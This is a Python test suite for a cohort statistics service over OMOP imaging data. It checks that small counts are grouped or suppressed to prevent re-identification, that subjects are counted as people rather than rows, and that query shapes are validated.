    result = make_other_category(results, min_count=5)

    expected = [
        {"value": OTHER_LABEL, "count": 6},  # 3 + 2 + 1
    ]

    assert result == expected


def test_make_other_category_empty_list():
    """
    Test make_other_category with empty results list.
    """
    results = []

    result = make_other_category(results, min_count=5)

    expected = []

    assert result == expected


def test_make_other_category_custom_min_count():
    """
    Test make_other_category with custom min_count parameter.
    """
    results = [
        {"value": "A", "count": 15},
        {"value": "B", "count": 12},
        {"value": "C", "count": 8},  # Below threshold of 10
        {"value": "D", "count": 5},  # Below threshold of 10
    ]

    result = make_other_category(results, min_count=10)

    expected = [
        {"value": "A", "count": 15},
        {"value": "B", "count": 12},
        {"value": OTHER_LABEL, "count": 13},  # 8 + 5
    ]

    assert result == expected


@patch("data_access_api.services.cohort.get_settings")
def test_make_other_category_defaults_to_configured_threshold(mock_get_settings):
    """Omitting min_count resolves COHORT_QUERY_THRESHOLD at call time.

    Resolving in the body rather than as a default argument is what lets a per-trust override
    apply: a default argument would bind the value once at import.
    """
    mock_get_settings.return_value.COHORT_QUERY_THRESHOLD = 20
    results = [
        {"value": "A", "count": 25},
        {"value": "B", "count": 15},  # Below the configured 20, so folded — and dropped, see below
    ]

    # B's 15 is below the configured floor, so A is folded in with it rather than shown alone
    # (A: 25 against a known total of 40 would give B away). The assertion pins that the
    # *configured* threshold (20, not the shipped 10) is what decided it.
    assert make_other_category(results) == [{"value": OTHER_LABEL, "count": 40}]


def test_make_other_category_never_relabels_a_single_small_bucket():
    """One sub-threshold bucket folded alone is that bucket's exact count under a new name.

    ``[CT: 300, Plain radiography: 4]`` at a floor of 10 must not become ``[CT: 300, Other: 4]``,
    telling a reader that exactly four studies carry the one other modality. Nor can it become
    ``[CT: 300]``: the cohort's 304 studies are published by the other imaging charts, and the
    difference is the same four.
    """
    results = [{"value": "CT", "count": 300}, {"value": "Plain radiography", "count": 4}]

    assert make_other_category(results, min_count=10) == [{"value": OTHER_LABEL, "count": 304}]


def test_make_other_category_folds_the_smallest_shown_bucket_when_the_remainder_is_below_the_threshold():
    """Two small buckets summing below the floor are still a sub-threshold count, and dropping them
    would leave it to be read off the chart's total. The smallest shown bucket joins them."""
    results = [
        {"value": "A", "count": 30},
        {"value": "B", "count": 12},
        {"value": "C", "count": 4},
        {"value": "D", "count": 3},
    ]

    assert make_other_category(results, min_count=10) == [
        {"value": "A", "count": 30},
        {"value": OTHER_LABEL, "count": 19},
    ]


def test_make_other_category_folds_only_one_bucket_on_a_tie():
    """Every shown bucket reaches the floor, so one is always enough; on a tie the later one goes."""
    results = [{"value": "A", "count": 12}, {"value": "B", "count": 12}, {"value": "C", "count": 1}]

    assert make_other_category(results, min_count=10) == [
        {"value": "A", "count": 12},
        {"value": OTHER_LABEL, "count": 13},
    ]


def test_make_other_category_leaves_out_nothing_or_at_least_the_threshold():
    """Whatever the chart leaves out can be read off its known total, so it is 0 or >= the floor."""
    for counts in ([25, 15, 9, 5, 2], [20, 12, 8], [10, 9], [9, 9], [300, 4], [11, 11, 11, 3]):
        results = [{"value": str(i), "count": count} for i, count in enumerate(counts)]

        shown = make_other_category(results, min_count=10)

        assert all(item["count"] >= 10 for item in shown)
        left_out = sum(counts) - sum(item["count"] for item in shown)
        assert left_out == 0 or left_out >= 10, (counts, shown)


def test_make_other_category_drops_everything_when_the_whole_total_is_below_the_threshold():
    results = [{"value": "A", "count": 4}, {"value": "B", "count": 3}]

    assert make_other_category(results, min_count=10) == []


def test_make_other_category_emits_other_once_the_folded_total_clears_the_threshold():
    """Buckets whose total reaches the floor are published as one "Other" bucket."""
    results = [{"value": "A", "count": 30}, {"value": "B", "count": 6}, {"value": "C", "count": 4}]

    assert make_other_category(results, min_count=10) == [
        {"value": "A", "count": 30},
        {"value": OTHER_LABEL, "count": 10},
    ]


# Additional integration tests for get_statistics with the new helper functions


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_no_person_id_column(mock_read_sql):
    """
    Test get_statistics when DataFrame has no person_id column (should return empty age/sex distributions).
    """
    mock_df = pd.DataFrame(
        {
            "modality": ["CT", "MR", "XR"] * 10,
            "manufacturer": ["GE", "Siemens", "Philips"] * 10,
            "accession_id": [f"id_{i}" for i in range(30)],
        }
    )

    def read_sql_side_effect(query, *args, **kwargs):
        if "modality" in str(query):
            return pd.DataFrame({"modality": ["CT", "MR", "XR"], "count": [15, 10, 5]})
        return pd.DataFrame({"subject_count": [30]})

    mock_read_sql.side_effect = read_sql_side_effect

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="no_person_id_test",
        query="SELECT modality, manufacturer, accession_id FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    result = get_statistics(mock_df, query_input, threshold=10)

    assert result.record_count == 30
    # Modality Distribution alone: the cohort projects accession_id, so it describes imaging even
    # though it exposes no person_id for the age/sex charts. No series is built from its columns.
    assert [item["name"] for item in result.data] == [
        "Modality Distribution",
        "Body Site Distribution",
        "Study Year Distribution",
        "Studies Per Patient Distribution",
    ]

    # Check that age and sex distributions are empty
    age_data = next((item for item in result.data if item["name"] == "Age Distribution"), None)
    assert age_data is None

    sex_data = next((item for item in result.data if item["name"] == "Sex Distribution"), None)
    assert sex_data is None

    modality_data = next((item for item in result.data if item["name"] == "Modality Distribution"), None)
    assert modality_data is not None
    # The 5-study XR bucket is below the threshold of 10. Folded alone it would be published
    # verbatim as "Other: 5", and dropped it is 30 - 15 - 10, so MR goes into the grouped bucket too.
    assert modality_data["results"] == [
        {"value": "CT", "count": 15},
        {"value": OTHER_LABEL, "count": 15},
    ]


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_with_person_id_column(mock_read_sql):
    """
    Test get_statistics when DataFrame has person_id column.
    Should include age and sex distributions with make_other_category applied.
    """
    # Mock the main query result with person_id
    mock_df = pd.DataFrame(
        {
            # 30 records, 30 distinct people. Five people across 30 rows would now be suppressed:
            # the threshold counts subjects, not rows.
            "person_id": list(range(30)),
            "modality": ["CT", "MR", "XR"] * 10,
            "accession_id": [f"id_{i}" for i in range(30)],
        }
    )

    # Mock the age distribution query result
    mock_age_data = pd.DataFrame(
        {
            "age_group": [20.0, 30.0, 40.0],
            "count": [15, 12, 10],  # All >= COHORT_QUERY_THRESHOLD (10)
        }
    )

    # Mock the sex distribution query result
    mock_sex_data = pd.DataFrame(
        {
            "sex": ["M", "F"],
            "count": [18, 12],  # Both >= COHORT_QUERY_THRESHOLD (10)
        }
    )

    # Configure mocks to return different data based on query
    def read_sql_side_effect(query, *args, **kwargs):
        query_str = str(query)
        if "year_of_birth" in query_str:
            return mock_age_data
        elif "gender_source_value" in query_str:
            return mock_sex_data
        elif "modality" in query_str:
            return pd.DataFrame({"modality": ["CT", "MR"], "count": [20, 10]})
        else:
            # Main query
            return mock_df

    mock_read_sql.side_effect = read_sql_side_effect

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="with_person_id_test",
        query="SELECT person_id, modality, accession_id FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    result = get_statistics(mock_df, query_input, threshold=10)

    assert result.record_count == 30
    assert [item["name"] for item in result.data] == [
        "Age Distribution",
        "Sex Distribution",
        "Ethnicity Distribution",
        "Condition Distribution",
        "Modality Distribution",
        "Body Site Distribution",
        "Study Year Distribution",
        "Studies Per Patient Distribution",
    ]

    # Check that age distribution is present
    age_data = next((item for item in result.data if item["name"] == "Age Distribution"), None)
    assert age_data is not None
    # With COHORT_QUERY_THRESHOLD=10, all counts >= 10 are kept separate
    assert len(age_data["results"]) == 3
    assert {"value": "20-29", "count": 15} in age_data["results"]
    assert {"value": "30-39", "count": 12} in age_data["results"]
    assert {"value": "40-49", "count": 10} in age_data["results"]

    # Check that sex distribution is present
    sex_data = next((item for item in result.data if item["name"] == "Sex Distribution"), None)
    assert sex_data is not None
    # Both M and F have counts >= 10
    assert len(sex_data["results"]) == 2
    assert {"value": "M", "count": 18} in sex_data["results"]
    assert {"value": "F", "count": 12} in sex_data["results"]

    # Verify read_sql was called for age and sex distribution queries
    # (duplicate calls for the same query are served from the query cache)
    assert mock_read_sql.call_count >= 2


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_with_person_id_and_low_count_categories(mock_read_sql):
    """
    Test get_statistics when age/sex distributions have low-count categories.
    Should group low-count entries into 'Other' category.
    """
    # Mock the main query result
    mock_df = pd.DataFrame(
        {
            "person_id": list(range(1, 31)),  # 30 unique person IDs
            "modality": ["CT"] * 30,
            "accession_id": [f"id_{i}" for i in range(30)],
        }
    )

    # Mock age distribution with some low-count age groups
    mock_age_data = pd.DataFrame(
        {
            "age_group": [20.0, 30.0, 40.0, 50.0, 60.0],
            "count": [25, 15, 9, 5, 2],  # Last 3 are below threshold of 10
        }
    )

    # Mock sex distribution with low-count category
    mock_sex_data = pd.DataFrame(
        {
            "sex": ["M", "F", "U"],
            "count": [20, 12, 8],  # 'U' is below threshold of 10
        }
    )

    def read_sql_side_effect(query, *args, **kwargs):
        query_str = str(query)
        if "year_of_birth" in query_str:
            return mock_age_data
        elif "gender_source_value" in query_str:
            return mock_sex_data
        else:
            return mock_df

    mock_read_sql.side_effect = read_sql_side_effect

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="low_count_test",
        query="SELECT person_id, modality, accession_id FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    result = get_statistics(mock_df, query_input, threshold=10)

    # Check age distribution has 'Other' category
    age_data = next((item for item in result.data if item["name"] == "Age Distribution"), None)
    assert age_data is not None
    # With COHORT_QUERY_THRESHOLD=10: 20-29 (25), 30-39 (15) are kept separate;
    # 40-49 (9), 50-59 (5), 60-69 (2) grouped into Other
    assert len(age_data["results"]) == 3
    assert {"value": "20-29", "count": 25} in age_data["results"]
    assert {"value": "30-39", "count": 15} in age_data["results"]
    other_age = next((item for item in age_data["results"] if item["value"] == OTHER_LABEL), None)
    assert other_age is not None
    assert other_age["count"] == 16  # 9+5+2

    # Check sex distribution hides the small bucket
    sex_data = next((item for item in result.data if item["name"] == "Sex Distribution"), None)
    assert sex_data is not None
    # With COHORT_QUERY_THRESHOLD=10, U (8) is below the floor. Shown alone under "Other" it
    # would be its exact count, and dropped it could be read off M + F against the age chart's
    # total, so the smallest shown bucket, F (12), is grouped with it.
    assert sex_data["results"] == [{"value": "M", "count": 20}, {"value": OTHER_LABEL, "count": 20}]


# ---------------------------------------------------------------------------
# count_distinct_subjects — the unit the disclosure threshold is measured in
# ---------------------------------------------------------------------------


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_counts_people_not_rows(mock_read_sql):
    """Thirty studies belonging to three people are three subjects, not thirty."""
    df = pd.DataFrame({"person_id": [1, 2, 3] * 10, "accession_id": [f"id_{i}" for i in range(30)]})

    assert count_distinct_subjects(df) == 3
    # person_id is authoritative and direct, so no database round trip is needed for it.
    mock_read_sql.assert_not_called()


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_resolves_accessions_through_image_occurrence(mock_read_sql):
    """Without person_id, an imaging cohort is counted through omop.image_occurrence."""
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [4]})
    df = pd.DataFrame({"accession_id": [f"id_{i}" for i in range(20)]})

    assert count_distinct_subjects(df) == 4

    executed = str(mock_read_sql.call_args[0][0])
    assert "COUNT(DISTINCT io.person_id)" in executed
    assert "omop.image_occurrence" in executed
    # Accession numbers are bound, never interpolated into the SQL.
    assert mock_read_sql.call_args.kwargs["params"]["accession_ids"] == [f"id_{i}" for i in range(20)]


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_deduplicates_accessions_before_binding(mock_read_sql):
    """Duplicate accession numbers are one study, so they are collapsed before the lookup (#1123)."""
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [1]})

    count_distinct_subjects(pd.DataFrame({"accession_id": ["ACC1", "ACC1", "ACC1"]}))

    assert mock_read_sql.call_args.kwargs["params"]["accession_ids"] == ["ACC1"]


def test_count_distinct_subjects_returns_none_when_cohort_exposes_neither():
    """A cohort with no subject column cannot be counted, and None must not read as zero."""
    assert count_distinct_subjects(pd.DataFrame({"age": range(30)})) is None


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_unresolved_accessions_count_nothing(mock_read_sql):
    """Accession numbers belonging to no imaging study contribute no subject — fail closed."""
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [0]})

    assert count_distinct_subjects(pd.DataFrame({"accession_id": ["not-an-accession"]})) == 0


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_survives_an_unexpected_result_shape(mock_read_sql):
    """An unexpected shape fails closed instead of raising a KeyError the routes would 500 on."""
    mock_read_sql.return_value = pd.DataFrame({"something_else": [7]})

    assert count_distinct_subjects(pd.DataFrame({"accession_id": ["ACC1"]})) == 0


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_is_cached_per_cohort_not_per_query_text(mock_read_sql):
    """Every accession lookup is the same SQL text with a different bound list, and the result goes
    through the query cache. The cache must key on the bound list too, or the second cohort to be
    counted is gated on the first cohort's subjects. A repeat of the same list is a cache hit."""
    # Distinct per-cohort answers, both within their cohort's row count so the row-count bound
    # in count_distinct_subjects cannot mask a cache hit returning the wrong cohort's figure.
    counts = {("ACC1", "ACC2"): 2, ("ACC3", "ACC4", "ACC5"): 1}
    mock_read_sql.side_effect = lambda query, engine, params: pd.DataFrame(
        {"subject_count": [counts[tuple(params["accession_ids"])]]}
    )

    assert count_distinct_subjects(pd.DataFrame({"accession_id": ["ACC1", "ACC2"]})) == 2
    assert count_distinct_subjects(pd.DataFrame({"accession_id": ["ACC3", "ACC4", "ACC5"]})) == 1
    assert mock_read_sql.call_count == 2

    # Same cohort again: served from the cache, still its own count.
    assert count_distinct_subjects(pd.DataFrame({"accession_id": ["ACC1", "ACC2"]})) == 2
    assert mock_read_sql.call_count == 2


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_suppresses_many_studies_from_few_patients(mock_read_sql):
    """Thirty studies from three patients is below a floor of ten, however many rows it is."""
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [3]})
    df = pd.DataFrame({"accession_id": [f"id_{i}" for i in range(30)], "modality": ["CT"] * 30})

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="few_patients",
        query="SELECT accession_id, modality FROM omop.image_occurrence",
        trust_id="mock_trust",
    )
    stats = get_statistics(df, query_input, threshold=10)

    assert stats.suppressed is True
    assert stats.record_count == 0
    assert stats.data == []


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_suppresses_a_cohort_whose_subjects_cannot_be_counted(mock_read_sql):
    """An unestablished subject count is not a safe one, so it suppresses like a small one."""
    df = pd.DataFrame({"age": range(50)})

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="no_subject_column",
        query="SELECT age FROM omop.person",
        trust_id="mock_trust",
    )
    stats = get_statistics(df, query_input, threshold=10)

    assert stats.suppressed is True
    assert stats.record_count == 0


@patch("data_access_api.services.cohort._read_frame")
def test_count_distinct_subjects_never_exceeds_the_row_count(mock_read_sql):
    """Three accession numbers resolving to twelve people count as three.

    ``image_occurrence.accession_id`` is ``varchar NULL`` with no unique constraint, so the schema
    does not make it functional on ``person_id``; the row count is kept as the upper bound the
    old row check provided rather than letting the lookup clear a floor the cohort cannot.
    """
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [12]})

    assert count_distinct_subjects(pd.DataFrame({"accession_id": ["ACC1", "ACC2", "ACC3"]})) == 3


def test_count_distinct_subjects_tolerates_a_duplicated_person_id_column():
    """A projection carrying person_id twice is counted from the first copy, not raised on."""
    df = pd.DataFrame([[1, 25, 1], [2, 30, 2], [2, 35, 2]], columns=["person_id", "age", "person_id"])

    assert count_distinct_subjects(df) == 2


@patch("data_access_api.services.cohort.count_distinct_subjects", side_effect=RuntimeError("connection reset"))
def test_get_statistics_suppresses_when_the_subject_count_cannot_be_taken(mock_count):
    """A failed count is suppressed like an unestablished one, never a 500.

    /cohort undertakes to answer every cohort with a normal response; the route's catch-all
    turned a lookup error inside the count into ``500 Statistics aggregation failed.``.
    """
    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="query_1",
        query="SELECT accession_id FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    result = get_statistics(pd.DataFrame({"accession_id": [f"ACC{i}" for i in range(30)]}), query_input, threshold=10)

    assert result.suppressed is True
    assert result.record_count == 0
    assert result.data == []


@patch("data_access_api.services.cohort._read_frame")
@patch("data_access_api.services.cohort.get_modality_distribution", side_effect=RuntimeError("connection reset"))
def test_get_statistics_reports_no_modalities_when_the_lookup_fails(mock_modality, mock_read_sql):
    """A failed modality lookup empties the chart instead of failing a cohort already answered."""
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [30]})
    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="query_1",
        query="SELECT accession_id FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    result = get_statistics(pd.DataFrame({"accession_id": [f"ACC{i}" for i in range(30)]}), query_input, threshold=10)

    assert result.suppressed is False
    modality = next(item for item in result.data if item["name"] == "Modality Distribution")
    assert modality["results"] == []


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_logs_an_unexpected_result_shape(mock_read_sql, caplog):
    """An unlabelled result is reported as no modalities *and* leaves an operator a trail."""
    mock_read_sql.return_value = pd.DataFrame({"unexpected": [1]})

    with caplog.at_level("ERROR"):
        result = get_modality_distribution(pd.DataFrame({"accession_id": ["ACC1"]}))

    assert result == {"name": "Modality Distribution", "results": []}
    assert "unexpected shape" in caplog.text


# ---------------------------------------------------------------------------
# get_modality_distribution — only meaningful when the cohort covers imaging
# ---------------------------------------------------------------------------


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_breaks_studies_down_by_modality(mock_read_sql):
    """The cohort's accession numbers are resolved to their studies' modalities."""
    mock_read_sql.return_value = pd.DataFrame({"modality": ["CT", "MR"], "count": [12, 8]})
    df = pd.DataFrame({"accession_id": [f"ACC{i}" for i in range(20)]})

    result = get_modality_distribution(df)

    assert result["name"] == "Modality Distribution"
    assert result["results"] == [{"value": "CT", "count": 12}, {"value": "MR", "count": 8}]

    executed = str(mock_read_sql.call_args[0][0])
    assert "omop.image_occurrence" in executed
    # LEFT JOIN with a fallback: a trust missing its OMOP vocabulary still gets an answer,
    # labelled with the raw concept id rather than a name (FLIP#967).
    assert "LEFT JOIN omop.concept" in executed
    assert "COALESCE" in executed
    # Accession numbers are bound, never interpolated.
    assert mock_read_sql.call_args.kwargs["params"]["accession_ids"] == [f"ACC{i}" for i in range(20)]


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_counts_studies_not_people(mock_read_sql):
    """Modality is a property of a study, so the query counts distinct accessions.

    This is deliberately a different unit from the age and sex charts beside it: one patient with
    a CT and an MR is one person there and two studies here. It is not series either: a
    three-series MR study is one MR (FLIP#2582), where counting image occurrences made it three.
    """
    mock_read_sql.return_value = pd.DataFrame({"modality": ["CT"], "count": [2]})

    get_modality_distribution(pd.DataFrame({"accession_id": ["ACC1", "ACC2"]}))

    sql = str(mock_read_sql.call_args[0][0])
    assert "COUNT(DISTINCT io.accession_id)" in sql
    assert "image_occurrence_id" not in sql


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_is_empty_without_accession_ids(mock_read_sql):
    """A tabular cohort has no studies to describe, so the chart is empty and costs no query."""
    result = get_modality_distribution(pd.DataFrame({"person_id": range(30), "age": range(30)}))

    assert result == {"name": "Modality Distribution", "results": []}
    mock_read_sql.assert_not_called()


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_is_empty_when_every_accession_id_is_null(mock_read_sql):
    """The column being projected is not enough: with no accession numbers in it there is nothing to
    look up, and an empty ``IN`` list must never reach the database."""
    result = get_modality_distribution(pd.DataFrame({"accession_id": [None, None, float("nan")]}))

    assert result == {"name": "Modality Distribution", "results": []}
    mock_read_sql.assert_not_called()


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_binds_each_accession_id_once_and_skips_nulls(mock_read_sql):
    """Duplicates collapse and nulls drop before the lookup, so the bound list is the cohort's
    distinct studies (a duplicate accession would otherwise not double a count, but a null in the
    ``IN`` list is a wasted, and on some drivers invalid, bind)."""
    mock_read_sql.return_value = pd.DataFrame({"modality": ["CT"], "count": [2]})

    get_modality_distribution(pd.DataFrame({"accession_id": ["ACC1", None, "ACC2", "ACC1"]}))

    assert mock_read_sql.call_args.kwargs["params"]["accession_ids"] == ["ACC1", "ACC2"]


@patch("data_access_api.services.cohort._read_frame")
def test_get_modality_distribution_survives_an_unexpected_result_shape(mock_read_sql):
    """An unexpected shape yields an empty chart rather than raising into the statistics path."""
    mock_read_sql.return_value = pd.DataFrame({"something_else": [1]})

    assert get_modality_distribution(pd.DataFrame({"accession_id": ["ACC1"]}))["results"] == []


# ---------------------------------------------------------------------------
# keep_imaging_accessions — what /cohort/accession-ids may release (FLIP#1259)
# ---------------------------------------------------------------------------


@patch("data_access_api.services.cohort._read_frame")
def test_keep_imaging_accessions_drops_values_that_are_not_imaging_accessions(mock_read_sql):
    """Only values omop.image_occurrence knows survive, in cohort order and with duplicates kept."""
    mock_read_sql.return_value = pd.DataFrame({"accession_id": ["ACC2", "ACC1"]})
    df = pd.DataFrame({"accession_id": ["ACC1", "1|1950", "ACC2", "ACC1", None]})

    kept = keep_imaging_accessions(df)

    assert kept["accession_id"].tolist() == ["ACC1", "ACC2", "ACC1"]
    executed = str(mock_read_sql.call_args[0][0])
    assert "omop.image_occurrence" in executed
    # Bound, never interpolated, and each distinct value once.
    assert mock_read_sql.call_args.kwargs["params"]["accession_ids"] == ["ACC1", "1|1950", "ACC2"]


@patch("data_access_api.services.cohort._read_frame")
def test_keep_imaging_accessions_releases_nothing_on_an_unexpected_shape(mock_read_sql):
    mock_read_sql.return_value = pd.DataFrame({"something_else": ["ACC1"]})

    assert keep_imaging_accessions(pd.DataFrame({"accession_id": ["ACC1"]})).empty


@patch("data_access_api.services.cohort._read_frame")
def test_keep_imaging_accessions_skips_the_lookup_for_an_empty_cohort(mock_read_sql):
    assert keep_imaging_accessions(pd.DataFrame({"accession_id": []})).empty
    mock_read_sql.assert_not_called()


# ---------------------------------------------------------------------------
# A query whose SELECT list names no subject column is refused for its shape (FLIP#1219)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "query",
    [
        "SELECT value_as_number FROM omop.observation",
        "SELECT gender_concept_id, year_of_birth AS yob FROM omop.person",
        # Postgres keeps a quoted alias as written, so the trust's person_id column is not there.
        'SELECT person_id AS "PERSON_ID" FROM omop.person',
        "WITH c AS (SELECT person_id FROM omop.person) SELECT 1 AS n FROM c",
        # A set operation takes its output names from its left-most SELECT.
        "SELECT year_of_birth FROM omop.person UNION SELECT person_id FROM omop.person",
        # accession_id alone no longer counts: every cohort returns person_id (FLIP#2582).
        "SELECT accession_id FROM omop.image_occurrence",
        "SELECT DISTINCT io.accession_id FROM omop.image_occurrence io",
    ],
)
def test_require_subject_column_refuses_an_explicit_projection_without_one(query):
    validate_query(query)

    with pytest.raises(HTTPException) as exc_info:
        require_subject_column(query)

    assert exc_info.value.status_code == 400
    assert exc_info.value.detail == UNCOUNTABLE_SUBJECTS_DETAIL
    # Marked as the validator's refusal, so trust-api relays the reason to the hub.
    assert exc_info.value.headers == {REFUSAL_HEADER: INVALID_QUERY}


@pytest.mark.parametrize(
    "query",
    [
        "SELECT person_id FROM omop.person",
        "SELECT person_id, accession_id FROM omop.image_occurrence",
        "SELECT DISTINCT io.person_id, io.accession_id FROM omop.image_occurrence io",
        "SELECT p.person_id, year_of_birth FROM omop.person p",
        "SELECT person_source_value AS person_id FROM omop.person",
        # Unquoted identifiers fold to lower case.
        "SELECT PERSON_ID FROM omop.person",
        "SELECT person_id FROM omop.person UNION SELECT year_of_birth FROM omop.person",
        # Not provable from the text: a star, or a name Postgres derives itself. The suppression in
        # get_statistics stays the backstop for these.
        "SELECT * FROM omop.observation",
        "SELECT o.* FROM omop.observation o",
        "SELECT COUNT(*) FROM omop.person",
        "SELECT person_id::text FROM omop.person",
        "SELECT (SELECT person_id FROM omop.person LIMIT 1)",
        "SELECT 1",
    ],
)
def test_require_subject_column_passes_what_it_cannot_prove_uncountable(query):
    validate_query(query)

    require_subject_column(query)


# ---------------------------------------------------------------------------
# One row per study for an imaging cohort; a tabular cohort may repeat a patient (FLIP#2582)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "frame",
    [
        # Three series rows of one study: the shape the prostate tutorial query used to have.
        pd.DataFrame({"person_id": [1, 1, 1, 2], "accession_id": ["A", "A", "A", "B"]}),
        # A projection carrying accession_id twice is judged on its first copy, not raised on.
        pd.DataFrame([[1, "A", "A"], [2, "A", "A"]], columns=["person_id", "accession_id", "accession_id"]),
    ],
    ids=["series-rows", "duplicated-column"],
)
def test_require_one_row_per_study_refuses_a_repeated_study(frame):
    with pytest.raises(HTTPException) as exc_info:
        require_one_row_per_study(frame)

    assert exc_info.value.status_code == 400
    assert exc_info.value.detail == DUPLICATE_ACCESSION_ROWS_DETAIL
    # Marked as the validator's refusal, so trust-api relays the reason to the hub.
    assert exc_info.value.headers == {REFUSAL_HEADER: INVALID_QUERY}


@pytest.mark.parametrize(
    "frame",
    [
        # A patient with two studies is two rows of an imaging cohort; the unit is the study.
        pd.DataFrame({"person_id": [1, 1, 2], "accession_id": ["A", "B", "C"]}),
        pd.DataFrame({"person_id": [1, 2, 3], "age": [40, 50, 60]}),
        # No accession_id: a tabular cohort may have one row per visit (longitudinal).
        pd.DataFrame({"person_id": [1, 1, 2], "visit_date": ["2020", "2021", "2020"]}),
        # A missing accession is not a repeated one.
        pd.DataFrame({"person_id": [1, 2, 3], "accession_id": ["A", None, None]}),
        # Nothing to judge: the threshold backstop answers a frame with neither column.
        pd.DataFrame({"value": [1, 1, 1]}),
        pd.DataFrame({"person_id": []}),
    ],
    ids=["patient-with-two-studies", "tabular", "visit-rows", "null-accessions", "no-unit-column", "empty"],
)
def test_require_one_row_per_study_passes_other_shapes(frame):
    require_one_row_per_study(frame)
